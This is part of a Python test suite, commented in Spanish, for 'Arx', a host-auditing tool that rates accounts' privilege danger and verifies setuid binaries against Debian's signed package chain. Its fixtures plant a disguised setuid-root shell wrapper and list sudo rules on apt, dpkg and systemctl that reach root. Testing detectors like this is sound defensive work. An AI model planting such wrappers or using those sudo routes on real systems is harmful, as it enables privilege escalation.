        self.assertIs(self.ask(unverified="no lo trae"), False)

    def test_cannot_say(self):
        self.assertIsNone(self.ask(releases=()))
        self.assertIsNone(self.ask(certs=()))
        self.assertIsNone(self.ask(unsupported=True))
        self.assertIsNone(self.ask(unverified="trae"))

    def test_rpm(self):
        from arx.modules import rpmtrust

        class H:
            def __init__(self, signer, at=2000000000):
                self.signer, self.int = (lambda: signer), (lambda name: at)
        with mock.patch.object(users, "load_known", lambda: {"sealed_at": "2026-01-01T00:00:00Z"}), \
                mock.patch.object(rpmtrust, "imported_keys", lambda: {"deadbeef"}):
            self.assertTrue(users._rpm_unsigned(H(None)))
            self.assertTrue(users._rpm_unsigned(H("00000000cafecafe")))
            self.assertFalse(users._rpm_unsigned(H("00000000deadbeef")))
            self.assertFalse(users._rpm_unsigned(H(None, 1000)))          # ya estaba


class VerifyNow(Tree):
    """rev-013-f1d (decisión del coordinador): lo que lo sellado aún no juzgó (el informe tras instalar) se juzga al
    momento contra la cadena firmada del repositorio (Release → Packages → .deb), simulada aquí; sin red, el informe lo
    dice como algo que mirar, sin subir a nadie de nivel."""

    anchor_fpr = DEB   # la llave del disco: la de los archivos de Debian (archivekeys)
    extra: dict = {}

    def chain(self, deb_md5sums: bytes | None, records: bool = True):
        """Nada sellado; el repositorio firmado trae bubblewrap y su .deb trae `deb_md5sums` (None: sin red)."""
        import hashlib
        from arx.modules import aptchain, pkgdb, pkgseal
        info = os.path.join(self.d, "dpkg-info")
        os.makedirs(info, exist_ok=True)
        self.bwrap = self.write("usr/local/bin/bwrap", "#!/bin/sh -p", 0o4755)      # el de la revisión
        self.sums = os.path.join(info, "bubblewrap.md5sums")
        good = f"{hashlib.md5(b'bubblewrap de verdad').hexdigest()}  usr/bin/bwrap\n".encode()
        with open(self.sums, "wb") as f:
            f.write(good + f"{hashlib.md5(b'#!/bin/sh -p').hexdigest()}  {self.bwrap.lstrip('/')}\n".encode())
        status = {"name": "bubblewrap", "arch": "arm64", "version": "0.11.0-2", "conffiles": {}}
        key = ("bubblewrap", "arm64", "0.11.0-2")
        rec = {"sha256": "ab" * 32, "release": "r", "filename": "f.deb", "size": 1}
        for obj, name, value in (
                (aptchain, "DPKG_INFO", info), (pkgdb, "backend", lambda: "dpkg"),
                (pkgseal, "manifest_ok", lambda pkg, path=None: None),               # nada sellado todavía
                (pkgseal, "_status_for", lambda pkg: dict(status) if pkg.startswith("bubblewrap")
                 else self.extra.get(pkg)),
                (pkgseal, "load", lambda: {}),
                (pkgseal, "current_anchors", lambda: {self.anchor_fpr: ["/etc/apt/k.gpg"]}),
                (pkgseal, "anchor_certs", lambda store, pinned=None: [object()] if store.get("anchors") else []),
                (aptchain, "release_files", lambda: []),
                (aptchain, "signed_records", lambda certs, wanted, known=None: (
                    known.add("bubblewrap") if known is not None and records else None) or (
                    {key: [rec]} if records else {})),
                (aptchain, "installed_md5sums", lambda name, arch: (open(self.sums, "rb").read(), self.sums)),
                (aptchain, "local_debs", lambda name, ver, arch: ["/cache/bubblewrap.deb"] if deb_md5sums else []),
                (aptchain, "deb_manifest", lambda path: {"sha256": "ab" * 32, "md5sums_raw": deb_md5sums}),
                (aptchain, "download", lambda *a, **k: None)):
            patch = mock.patch.object(obj, name, value)
            patch.start()
            self.addCleanup(patch.stop)
        users._claims_memo.clear()
        return good

    def inv_now(self, pkg="bubblewrap"):
        suid = [("/usr/local/bin/bwrap", os.lstat(self.bwrap), pkg)]
        real = lambda path, p: users.packaged_setuid(self.root + path, p)   # noqa: E731 - las rutas del árbol
        now = lambda path, p: users.verify_claim_now(self.root + path, p)   # noqa: E731
        ctx = self.ctx(suid=suid, escapes=lambda path: True, packaged_setuid=real, verify_now=now)
        return ctx, {a["name"]: a for a in users.inventory(ctx, note=False)}

    def test_a_setuid_wrapper_in_setup_is_level_4_against_the_signed_chain(self):
        good = self.chain(deb_md5sums=None)
        self.chain(deb_md5sums=good)               # el .deb firmado no trae la línea añadida a mano
        ctx, inv = self.inv_now()
        self.assertEqual(inv["bob"]["level"], 4)
        self.assertIn("suid_escape", [p["code"] for p in inv["bob"]["paths"]])
        self.assertEqual(ctx["unchecked_setuid"], [])

    def test_without_network_the_report_says_it_could_not_check_it(self):
        from arx.modules import report
        self.chain(deb_md5sums=None, records=False)                   # sin índices a mano ni red
        ctx, inv = self.inv_now()
        self.assertEqual(inv["bob"]["level"], 2)                      # no sube a nadie
        self.assertEqual(ctx["unchecked_setuid"], [("/usr/local/bin/bwrap", "bubblewrap", "norepo")])
        items = report.unchecked_items(ctx)
        self.assertEqual(len(items), 1)
        self.assertIn("1 programa(s) con privilegios que dicen ser de un paquete; Arx aún no ha podido comprobarlos: "
                      "/usr/local/bin/bwrap", items[0]["title"])
        self.assertEqual((items[0]["section"], items[0]["sev"]), ("accounts", "med"))
        self.assertFalse([n for n in ctx["notes"] if "bwrap" in n])   # algo que mirar, no una nota escondida

    def test_v3_a_key_planted_before_arx_does_not_exempt_and_is_said(self):
        from arx.modules import report
        good = self.chain(deb_md5sums=None)
        self.chain(deb_md5sums=good + b"")
        self.anchor_fpr = "F" * 40                   # la única llave, ninguna de las de los archivos de Debian
        ctx, inv = self.inv_now()
        self.assertEqual(inv["bob"]["level"], 2)    # sin llaves de fiar: no se exime ni se condena
        self.assertEqual(ctx["unchecked_setuid"], [("/usr/local/bin/bwrap", "bubblewrap", "norepo")])
        self.assertEqual(ctx["unknown_keys"], [{"fpr": "F" * 40, "files": ["/etc/apt/k.gpg"], "repos": []}])
        titles = [i["title"] for i in report.unchecked_items(ctx)]
        self.assertTrue(any("1 llave(s) de apt que no son de tu distribución ni firman ninguno de tus repositorios"
                            in t for t in titles), titles)

    def test_v2_a_mirror_that_does_not_answer_stops_at_the_deadline(self):
        from arx.modules import pkgseal
        self.chain(deb_md5sums=None)
        calls = []

        def hangs(*a, **k):
            calls.append(1)
            time.sleep(5)
            return ("signed", None)
        with mock.patch.object(pkgseal, "_verify_one", hangs), mock.patch.object(users, "VERIFY_NOW_S", 0.5):
            t = time.monotonic()
            users._signed_memo.clear()
            users.prime_signed_levels(["bubblewrap", "bubblewrap-otro"])
            self.assertLess(time.monotonic() - t, 3)
        self.assertEqual(users._signed_memo["bubblewrap"], (None, "timeout"))
        self.assertEqual(len(calls), 1)               # tras el primero que no contesta, no se intenta otro

    def test_v4_a_version_retired_from_the_repository_has_its_own_text(self):
        from arx.modules import pkgseal
        self.chain(deb_md5sums=None)
        with mock.patch.object(pkgseal, "_verify_one", lambda *a, **k: ("local", None)):
            users._signed_memo.clear()
            self.assertEqual(users._signed_level("bubblewrap"), (None, "retired"))
        self.assertIn("ya no está en su repositorio firmado", users.unchecked_text("retired", "/x"))

    def test_a_legitimate_helper_whose_package_is_the_signed_one_is_exempt(self):
        import hashlib
        self.chain(deb_md5sums=None)
        legit = self.write("usr/local/bin/bwrap", "bubblewrap de verdad", 0o4755)
        with open(self.sums, "wb") as f:
            f.write(f"{hashlib.md5(b'bubblewrap de verdad').hexdigest()}  {legit.lstrip('/')}\n".encode())
        signed = open(self.sums, "rb").read()
        self.chain(deb_md5sums=signed)
        with open(self.sums, "wb") as f:   # chain() lo reescribe: el instalado, el mismo que el firmado
            f.write(signed)
        with open(self.bwrap, "w") as f:
            f.write("bubblewrap de verdad")
        ctx, inv = self.inv_now()
        self.assertNotIn("suid_escape", [p["code"] for p in inv["bob"]["paths"]])
        self.assertEqual(ctx["unchecked_setuid"], [])

    def test_u2_a_key_added_to_the_md5sums_of_the_keyring_package_is_not_official(self):
        """U2: antes del primer sello solo valen las llaves de los archivos de la distribución que trae Arx; lo que
        guarda dpkg de debian-archive-keyring (que root reescribe antes de instalar Arx) no hace oficial a nadie."""
        good = self.chain(deb_md5sums=None)
        self.chain(deb_md5sums=good)
        self.anchor_fpr = "C" * 40   # en un llavero que el .md5sums de debian-archive-keyring da por suyo
        self.extra = {"debian-archive-keyring": {"name": "debian-archive-keyring", "arch": "all", "version": "1",
                                                 "conffiles": {"/etc/apt/k.gpg": "x"}}}
        ctx, inv = self.inv_now()
        self.assertEqual(inv["bob"]["level"], 2)
        self.assertEqual(ctx["unchecked_setuid"], [("/usr/local/bin/bwrap", "bubblewrap", "norepo")])
        self.assertEqual([k["fpr"] for k in ctx["unknown_keys"]], ["C" * 40])
        self.anchor_fpr = DEB        # la de verdad: ese mismo, juzgado contra la cadena firmada (Crítico)
        users._signed_memo.clear()
        ctx, inv = self.inv_now()
        self.assertEqual(inv["bob"]["level"], 4)

    def test_u2_a_distribution_without_keys_in_arx_stays_unchecked_with_its_text(self):
        self.chain(deb_md5sums=None)
        with mock.patch.object(archivekeys, "host_distro", lambda root="": None):
            ctx, inv = self.inv_now()
        self.assertEqual(inv["bob"]["level"], 2)
        self.assertEqual(ctx["unchecked_setuid"], [("/usr/local/bin/bwrap", "bubblewrap", "unknown_distro")])
        self.assertIn("cuyas llaves de archivo no trae Arx", users.unchecked_text("unknown_distro", "/x"))

    def test_u2_after_the_first_seal_only_the_distribution_keys_among_the_pinned_ones(self):
        """Con el sello: de las fijadas, las de los archivos (o una que trajo un paquete de llaves de la distribución
        ya verificado); una fijada al primer uso que no es de la distribución no sirve para eximir."""
        from arx.modules import pkgseal
        self.chain(deb_md5sums=None)
        used = []

        def certs(store, pinned=None):
            used.append(set(pinned or ()))
            return [object()] if pinned else []
        store = {"anchors": {DEB: {"files": ["/a"], "how": "tofu"}, "D" * 40: {"files": ["/b"], "how": "tofu"},
                             "E" * 40: {"files": ["/c"], "how": "package:debian-archive-keyring"},
                             "9" * 40: {"files": ["/d"], "how": "package:docker-ce"}}}
        with mock.patch.object(pkgseal, "load", lambda: store), \
                mock.patch.object(pkgseal, "pinned_fprs", lambda st=None: set(store["anchors"])), \
                mock.patch.object(pkgseal, "anchor_certs", certs):
            users.UNKNOWN_KEYS.clear()
            users._anchor_certs_now()
        self.assertEqual(used, [{DEB, "E" * 40}])
        self.assertEqual(sorted(users.UNKNOWN_KEYS), ["9" * 40, "D" * 40])

    def test_u3_the_key_of_a_third_party_repository_is_a_note(self):
        from types import SimpleNamespace
        from arx.modules import aptchain, report
        self.chain(deb_md5sums=None)
        self.anchor_fpr = "D" * 40
        docker = SimpleNamespace(fields={"origin": "Docker", "suite": "trixie"}, path="/x_InRelease")
        with mock.patch.object(aptchain, "release_files", lambda: ["/x_InRelease"]), \
                mock.patch.object(aptchain, "keyring_certs", lambda path, want=None: [object()]), \
                mock.patch.object(aptchain, "load_release", lambda path, certs: docker):
            ctx, _inv = self.inv_now()
        self.assertEqual(ctx["unknown_keys"], [{"fpr": "D" * 40, "files": ["/etc/apt/k.gpg"], "repos": ["Docker trixie"]}])
        items = report.unchecked_items(ctx)
        self.assertFalse([i for i in items if "llave(s) de apt" in i["title"]])
        self.assertTrue([n for n in ctx["notes"] if n.startswith("Docker trixie firma con su propia llave")], ctx["notes"])
        self.assertIn("sin una firma de confianza", users.unchecked_text("norepo", "/x"))   # U3: habla del repositorio

    def test_arx_users_uses_the_seal_and_does_not_go_to_the_network(self):
        self.chain(deb_md5sums=None)
        suid = [("/usr/local/bin/bwrap", os.lstat(self.bwrap), "bubblewrap")]
        real = lambda path, p: users.packaged_setuid(self.root + path, p)   # noqa: E731
        with mock.patch.object(users, "verify_claim_now", side_effect=AssertionError("arx users fue a la red")):
            ctx = self.ctx(suid=suid, escapes=lambda path: True, packaged_setuid=real)
            {a["name"]: a for a in users.inventory(ctx, note=False)}
        self.assertTrue([n for n in ctx["notes"] if "bwrap" in n])     # en arx users, la nota de siempre


class FakeEngine:
    def __init__(self, obj):
        self.obj, self.last = obj, {"model": "fake-1"}

    def providers_in_order(self):
        return ["fake"]

    def ask_json(self, messages, system, schema, name="result", max_tokens=None):
        self.messages, self.system = messages, system
        if isinstance(self.obj, Exception):
            raise self.obj
        return self.obj, "fake", "native"


class Explain(Tree):
    def test_the_template_without_ai(self):
        ctx = self.ctx()
        a = users.assess(next(x for x in ctx["accounts"] if x["name"] == "admin1"), ctx)
        ex = users.explain_template(a, ctx)
        self.assertEqual(ex["by"], "template")
        self.assertIn("admin1 tiene nivel de peligro 4 (Crítico)", ex["summary"])
        self.assertIn("puede entrar por SSH solo con contraseña (sin segundo factor)", ex["does_not_fit"])
        self.assertIn("trátala como comprometida", ex["recommendation"])

    def test_the_ai_explains_the_dossier_and_cites_only_real_facts(self):
        ctx = self.ctx()
        a = users.assess(next(x for x in ctx["accounts"] if x["name"] == "deploy"), ctx)
        eng = FakeEngine({"summary": "deploy puede hacerlo todo por docker.", "timeline": ["x"],
                          "does_not_fit": [], "recommendation": "Quítale docker si no lo usa.",
                          "evidence_used": ["F1", "F999"]})
        ex = users.explain_ai(a, ctx, cfg={"providers": {"fake": "m"}}, eng=eng)
        self.assertEqual(ex["by"], "ai")
        self.assertEqual(ex["evidence_used"], ["F1"])
        data = eng.messages[0]["content"]
        self.assertIn("telemetry-", data)
        self.assertIn("docker", data)
        self.assertNotIn("$6$", data)

    def test_a_broken_answer_falls_back_to_the_template(self):
        ctx = self.ctx()
        a = users.assess(next(x for x in ctx["accounts"] if x["name"] == "alice"), ctx)
        for obj in ({"summary": ""}, RuntimeError("down")):
            self.assertIsNone(users.explain_ai(a, ctx, cfg={"providers": {"fake": "m"}}, eng=FakeEngine(obj)))
        self.assertIsNone(users.explain_ai(a, ctx, cfg={}, eng=type("E", (), {"providers_in_order": lambda s: []})()))


class Parsing(unittest.TestCase):
    def setUp(self):
        hermetic_admins(self)

    def test_sudo_grants_keep_the_tags_through_the_list(self):
        out = ("Matching Defaults entries for x on h:\n    env_reset\n\nUser x may run the following commands on h:\n"
               "    (root) NOPASSWD: /usr/bin/apt, /usr/bin/dnf\n    (ALL : ALL) ALL\n    (postgres) ALL\n"
               "    (root) !/usr/bin/su\n")
        g = users.sudo_grants(out)
        self.assertEqual([(x["cmd"], x["nopasswd"], x["root"]) for x in g if x["as_root"]],
                         [("/usr/bin/apt", True, True), ("/usr/bin/dnf", True, True), ("ALL", False, True)])
        self.assertEqual([(x["as_users"], x["root"]) for x in g if not x["as_root"]], [(["postgres"], False)])

    def test_the_package_manager_and_systemctl_reach_root_unless_the_command_is_fixed(self):
        """Decisión del 2026-12-19: sudo sobre apt, dpkg, dnf, yum, rpm o systemctl es Crítico (paginador, un .deb
        preparado, Pre-Invoke, systemctl edit, una unidad propia). Alto, solo lo acotado que no llega a root."""
        cases = {"/usr/bin/apt": (4, "sudo_packages"), "/usr/bin/dpkg": (4, "sudo_packages"),
                 "/usr/bin/dnf *": (4, "sudo_packages"), "/usr/bin/yum": (4, "sudo_packages"),
                 "/usr/bin/rpm": (4, "sudo_packages"), "/usr/bin/systemctl": (4, "sudo_services"),
                 "/usr/bin/systemctl *": (4, "sudo_services"),
                 "/usr/bin/dpkg -i /srv/pkgs/app.deb": (4, "sudo_packages"),        # la pregunta del conffile: shell
                 "/usr/bin/apt-get changelog nginx": (4, "sudo_packages"),          # el paginador
                 "/usr/bin/systemctl status nginx": (4, "sudo_services"),           # el paginador de status
                 "/usr/bin/systemctl restart nginx": (3, "sudo_command"),           # acotada, sin shell
                 "/usr/bin/apt-get update": (3, "sudo_command"),
                 "/usr/local/bin/backup.sh --daily": (3, "sudo_command")}
        for cmd, (level, code) in cases.items():
            out = f"User x may run the following commands on h:\n    (root) {cmd}\n"
            paths = users._sudo_paths(users.sudo_grants(out), [])
            self.assertEqual((paths[0]["level"], paths[0]["code"]), (level, code), cmd)
        pkg = users._sudo_paths(users.sudo_grants("User x may run the following commands on h:\n    (root) "
                                                  "/usr/bin/apt\n"), [])[0]["text"]
        self.assertEqual(pkg, "con sudo puede usar el gestor de paquetes (/usr/bin/apt), que permite actuar como "
                              "administrador")
        self.assertEqual(users.sudo_grants("Sorry, user x is not allowed to run sudo on h.\n"), [])

    def test_sudo_scope_reads_uids_groups_and_drop_ins(self):
        d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, d, True)
        os.makedirs(os.path.join(d, "etc/sudoers.d"))
        with open(os.path.join(d, "etc/sudoers"), "w") as f:
            f.write("# a comment\nroot ALL=(ALL) ALL\n%wheel ALL=(ALL) ALL\n#1500 ALL=(root) /bin/true\n"
                    "@includedir /etc/sudoers.d\n")
        with open(os.path.join(d, "etc/sudoers.d/90-ops"), "w") as f:
            f.write("ops ALL=(root) /usr/bin/systemctl\n")
        with open(os.path.join(d, "etc/sudoers.d/README.txt"), "w") as f:
            f.write("ghost ALL=(ALL) ALL\n")   # sudo ignora los que llevan un punto
        s = users.sudo_scope(d)
        self.assertEqual((s["everyone"], s["unknown"], s["users"], s["groups"], s["uids"]),
                         (False, False, {"root", "ops"}, {"wheel"}, {"1500"}))
        with open(os.path.join(d, "etc/sudoers.d/91-alias"), "w") as f:
            f.write("User_Alias ADMINS = a, %ops2, b\nADMINS ALL=(ALL) ALL\n")
        s = users.sudo_scope(d)   # el alias se resuelve: a, b y el grupo ops2, sin preguntar a todas
        self.assertEqual((s["unknown"], s["users"] >= {"a", "b"}, "ops2" in s["groups"]), (False, True, True))
        with open(os.path.join(d, "etc/sudoers.d/92-odd"), "w") as f:
            f.write("+admins ALL=(ALL) ALL\n")
        self.assertTrue(users.sudo_scope(d)["unknown"])   # un netgroup: a todas

    def test_wtmp_and_merge(self):
        text = ("alice    pts/0        203.0.113.9      Fri Dec 18 10:00:01 2026   still logged in\n"
                "reboot   system boot  6.1.0            Fri Dec 18 09:00:00 2026   still running\n")
        w = users.wtmp_logins(text)
        self.assertEqual(list(w), ["alice"])
        t = w["alice"][0]["t"]
        merged = users.merge_logins(w, {"alice": [{"t": t + 30, "origin": "203.0.113.9", "method": "publickey",
                                                    "fingerprint": "SHA256:x"}]})
        self.assertEqual(len(merged["alice"]), 1)   # el mismo acceso, una vez

    def test_ssh_password_alone(self):
        sshd = {"passwordauthentication": "no", "kbdinteractiveauthentication": "no", "authenticationmethods": "any",
                "permitrootlogin": "yes", "two_factor_pam": False}
        self.assertFalse(users.ssh_password_alone("x", sshd))
        self.assertTrue(users.ssh_password_alone("x", {**sshd, "passwordauthentication": "yes"}))
        self.assertFalse(users.ssh_password_alone("x", {**sshd, "passwordauthentication": "yes",
                                                        "authenticationmethods": "publickey,password"}))
        self.assertFalse(users.ssh_password_alone("root", {**sshd, "passwordauthentication": "yes",
                                                           "permitrootlogin": "prohibit-password"}))


class Cli(unittest.TestCase):
    def test_it_needs_root(self):
        from arx import cli
        from arx.modules import canaryops
        self.addCleanup(canaryops._reset_for_tests)
        with mock.patch("sys.stdout") as out:
            self.assertEqual(cli.main(["users"]), 2)
            self.assertEqual(cli.main(["users", "explain", "root"]), 2)
        self.assertIn("necesita root", "".join(c.args[0] for c in out.write.call_args_list))

    def test_run_cli_prints_the_cards_and_hides_who_cannot_act(self):
        t = Tree("setUp")
        t.setUp()
        self.addCleanup(t.doCleanups)
        ctx = t.ctx()
        with mock.patch.object(users, "_is_root", lambda: True), \
                mock.patch.object(users, "context", lambda **k: ctx), \
                mock.patch.dict(os.environ, {"ARX_COLOR": "never"}), \
                mock.patch("sys.stdout") as out:
            self.assertEqual(users.run_cli(), 0)
        text = "".join(c.args[0] for c in out.write.call_args_list)
        self.assertIn("deploy · Crítico", text)
        self.assertIn("no pueden entrar ni actuar: daemon, locked", text)
        self.assertNotIn("daemon · Sin acceso", text)


if __name__ == "__main__":
    unittest.main()
